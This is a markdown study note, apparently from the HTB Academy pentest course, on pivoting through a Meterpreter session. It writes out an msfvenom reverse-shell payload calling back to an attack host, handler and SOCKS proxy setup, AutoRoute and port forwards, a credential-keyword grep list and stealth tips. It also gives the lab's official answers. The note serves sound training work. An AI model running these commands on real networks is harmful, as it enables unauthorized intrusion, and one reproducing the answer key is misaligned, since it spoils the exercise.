```markdown
---
tags:
  - cpts
  - penetration-testing
  - meterpreter-tunneling-port-forwarding
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Meterpreter Tunneling & Port Forwarding

> **🎯 Objective:** Understand and apply Meterpreter tunneling and port forwarding techniques for network pivoting.

---

## 📋 Overview

When we have Meterpreter shell access on a pivot host, we can perform enumeration and pivoting without relying on SSH port forwarding. Meterpreter provides built-in tunneling capabilities that include SOCKS proxies, routing, and port forwarding.

**Based on HTB Academy Page 5: Meterpreter Tunneling & Port Forwarding**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.7 LPORT=8080 -f elf -o reverseShell
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set lhost 0.0.0.0
set lport 8080
run
scp reverseShell ubuntu@10.129.104.197:~
ssh ubuntu@10.129.104.197
chmod +x reverseShell
./reverseShell
```

### Service-Specific Enumeration

#### Ping Sweep with Meterpreter Module
```bash
meterpreter > run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
```

#### Alternative Ping Sweep Methods
**Linux Pivot Host (Bash):**
```bash
for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done
```
**Windows Pivot Host (CMD):**
```cmd
for /L %i in (1 1 254) do ping 172.16.5.%i -n 1 -w 100 | find "Reply"
```
**Windows Pivot Host (PowerShell):**
```powershell
1..254 | % {"172.16.5.$($_): $(Test-Connection -count 1 -comp 172.16.5.$($_) -quiet)"}
```

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Incompatible session platform warning during AutoRoute setup | Minor inconvenience | Low |
| SOCKS proxy connection issues due to misconfiguration | Network discovery failure | Medium |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Meterpreter Payload Generation
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.7 LPORT=8080 -f elf -o reverseShell
```

### Attack Vector 2: Configure SOCKS Proxy
```bash
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set version 4a
run
echo "socks4 127.0.0.1 9050" >> /etc/proxychains.conf
```

### Attack Vector 3: AutoRoute Configuration
```bash
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
run
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Techniques
None required for this scenario.

### Security Considerations
1. Minimize payload size for stealth.
2. Use HTTPS payloads when possible.
3. Clean up artifacts after assessment.
4. Monitor for detection during operations.

---

## Traffic Flow Analysis

### Local Port Forwarding Flow
```
[Attack Host:xfreerdp] → [localhost:3300] → [Meterpreter Session] → [Windows:3389]
```

### Reverse Port Forwarding Flow
```
[Windows Target] → [Ubuntu:1234] → [Meterpreter Session] → [Attack Host:8081]
```

### SOCKS Proxy Flow
```
[proxychains nmap] → [localhost:9050] → [SOCKS Proxy] → [Meterpreter Session] → [Target Network]
```

---

## Meterpreter vs SSH Tunneling Comparison

| **Aspect** | **Meterpreter Tunneling** | **SSH Tunneling** |
|------------|---------------------------|-------------------|
| Prerequisites | Meterpreter session | SSH access |
| Setup Complexity | Integrated in Metasploit | Requires SSH commands |
| SOCKS Proxy | Built-in auxiliary module | External tools needed |
| Port Forwarding | portfwd module | ssh -L/-R commands |
| Routing | AutoRoute module | Manual route setup |
| Session Management | Metasploit framework | Terminal sessions |
| Stealth | More detectable | Blends with SSH traffic |

---

## Troubleshooting Common Issues

### AutoRoute Compatibility Warnings
```bash
[!] SESSION may not be compatible with this module:
[!]  * incompatible session platform: linux
```
**Solution:** Proceed anyway, module usually works despite warning.

### SOCKS Proxy Connection Issues
1. Check if proxy is running.
2. Verify proxychains configuration.
3. Test connectivity using `proxychains curl -I http://172.16.5.19`.

### Port Forward Verification
```bash
meterpreter > portfwd list
netstat -antp | grep :3300
telnet localhost 3300
```

---

## HTB Academy Official Walkthrough

### Complete Step-by-Step Lab Solution

#### Question 1: Network Discovery
**"What two IP addresses can be discovered when attempting a ping sweep from the Ubuntu pivot host? (Format: x.x.x.x,x.x.x.x)"**

**Official Answer:** `172.16.5.19,172.16.5.129`

#### Question 2: AutoRoute Configuration
**"Which of the routes that AutoRoute adds allows 172.16.5.19 to be reachable from the attack host? (Format:x.x.x.x/x.x.x.x)"**

**Official Answer:** `172.16.5.0/255.255.254.0`

### Lab Success Criteria
✅ **Payload created and transferred successfully**
✅ **Meterpreter session established on pivot**
✅ **Ping sweep reveals two active IPs: 172.16.5.19, 172.16.5.129**
✅ **SOCKS proxy configured on port 9050**
✅ **AutoRoute adds route 172.16.5.0/255.255.254.0**
✅ **Network pivoting enabled through Meterpreter session**

---

## Best Practices

### Session Management
1. Background sessions properly with `bg` command.
2. Monitor active sessions with `sessions -l`.
3. Clean up port forwards when finished.
4. Document active routes for complex networks.

### Network Discovery
1. Use multiple discovery methods (ping, TCP scan).
2. Attempt discovery twice to build ARP cache.
3. Document discovered hosts for later reference.
4. Test connectivity before setting up tunnels.

---

## Command Reference

### Essential Meterpreter Commands
```bash
bg
sessions -l
run autoroute -s 172.16.5.0/23    # Add route
run autoroute -p                  # List routes
run autoroute -d 172.16.5.0/23    # Delete route
portfwd add -l 3300 -p 3389 -r 172.16.5.19    # Local forward
portfwd add -R -l 8081 -p 1234 -L 10.10.14.18  # Reverse forward
portfwd list                                    # List forwards
portfwd delete -i 1                            # Delete forward
```

### Metasploit Auxiliary Modules
```bash
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set version 4a
run

use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
run

use post/multi/gather/ping_sweep
set RHOSTS 172.16.5.0/23
run
```

---

## References

- **HTB Academy**: Pivoting, Tunneling & Port Forwarding - Page 5
- **Metasploit Documentation**: [Meterpreter Portfwd](https://docs.metasploit.com/)
- **SANS**: [Metasploit Pivoting Techniques](https://www.sans.org)
- **Rapid7**: [AutoRoute Module Documentation](https://rapid7.github.io/metasploit-framework/api/) 
```